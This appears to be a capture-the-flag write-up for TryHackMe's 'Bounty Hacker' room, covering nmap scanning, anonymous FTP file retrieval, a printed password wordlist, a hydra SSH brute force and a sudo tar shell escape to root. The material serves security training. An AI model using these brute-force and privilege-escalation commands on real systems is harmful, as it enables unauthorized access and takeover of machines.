# Bounty Hacker

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-23FE1B6930818E2B`
> Repository: migueltc13/TryHackMe
> Original path: write-ups/level2/Bounty Hacker/README.md
> Source: https://github.com/migueltc13/TryHackMe/blob/8fb919cacbb383a53c34f8f3dc20c5e82af2760a/write-ups/level2/Bounty%20Hacker/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

We assume that the username is lin, we could also perform a ssh username enumeration to retreive this info.

## Concept

We assume that the username is lin, we could also perform a ssh username enumeration to retreive this info.

## Objective

Reproduce the documented solution for Bounty Hacker and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration: nmap
- Initial access: FTP
- Initial access: FTP (command 2)
- Initial access: FTP (command 3)

## Tools

nmap, hydra

## Phases

### enumeration: Enumeration: nmap

Perform the documented Enumeration: nmap step.

```bash
nmap -A -sC -sV $IP
```

**Expected:** Starting Nmap 7.80 ( https://nmap.org ) at 2023-08-29 17:51 WEST
Nmap scan report for $IP
Host is up (0.079s latency).
Not shown: 967 filtered ports, 30 closed ports

PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| -rw-rw-r--    1 ftp      ftp           418 Jun 07  2020 locks.txt
|_-rw-rw-r--    1 ftp      ftp            68 Jun 07  2020 task.txt
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:{target_ip}
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 5
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status

22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 dc:f8:df:a7:a6:00:6d:18:b0:70:2b:a5:aa:a6:14:3e (RSA)
|   256 ec:c0:f2:d9:1e:6f:48

### exploitation: Initial access: FTP

locks.txt task.txt

```bash
ftp $IP
Connected to $IP.
220 (vsFTPd 3.0.3)
Name ($IP:z0d1ac): anonymous
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> get locks.txt
ftp> get task.txt
```

### exploitation: Initial access: FTP (command 2)

locks.txt task.txt

Documented artifact:
rEddrAGON
ReDdr4g0nSynd!cat3
Dr@gOn$yn9icat3
R3DDr46ONSYndIC@Te
ReddRA60N
R3dDrag0nSynd1c4te
dRa6oN5YNDiCATE
ReDDR4g0n5ynDIc4te
R3Dr4gOn2044
RedDr4gonSynd1cat3
R3dDRaG0Nsynd1c@T3
Synd1c4teDr@g0n
reddRAg0N
REddRaG0N5yNdIc47e
Dra6oN$yndIC@t3
4L1mi6H71StHeB357
rEDdragOn$ynd1c473
DrAgoN5ynD1cATE
ReDdrag0n$ynd1cate
Dr@gOn$yND1C4Te
RedDr@gonSyn9ic47e
REd$yNdIc47e
dr@goN5YNd1c@73
rEDdrAGOnSyNDiCat3
r3ddr@g0N
ReDSynd1ca7e

### exploitation: Initial access: FTP (command 3)

locks.txt task.txt

Documented artifact:
1.) Protect Vicious.
2.) Plan for Red Eye pickup on the moon.

-lin

### exploitation: Brute force: hydra

We assume that the username is lin, we could also perform a ssh username enumeration to retreive this info.

```bash
hydra $IP -l lin -P ~/Downloads/locks.txt -t 4 ssh
```

### exploitation: Brute force: hydra (command 2)

We assume that the username is lin, we could also perform a ssh username enumeration to retreive this info.

```bash
Hydra v9.2 (c) 2021 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2023-08-29 18:07:50
[DATA] max 16 tasks per 1 server, overall 16 tasks, 26 login tries (l:1/p:26), ~2 tries per task
[DATA] attacking ssh://$IP:22/
[22][ssh] host: $IP   login: lin   password: <REDACTED_SECRET>
1 of 1 target successfully completed, 1 valid password found
```

### analysis: Login via ssh

user.txt

```bash
ssh lin@$IP
```

### analysis: Login via ssh (command 2)

user.txt

```bash
cat ~/user.txt
<REDACTED_FLAG>
```

### privilege_escalation: Privilege escalation

GTFObins tar root.txt

```bash
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

### privilege_escalation: Privilege escalation (command 2)

GTFObins tar root.txt

```bash
# cat /root/root.txt
<REDACTED_FLAG>
```

## Source

- Repository: `migueltc13/TryHackMe`
- Path: `write-ups/level2/Bounty Hacker/README.md`
- Commit: `8fb919cacbb383a53c34f8f3dc20c5e82af2760a`
- URL: https://github.com/migueltc13/TryHackMe/blob/8fb919cacbb383a53c34f8f3dc20c5e82af2760a/write-ups/level2/Bounty%20Hacker/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
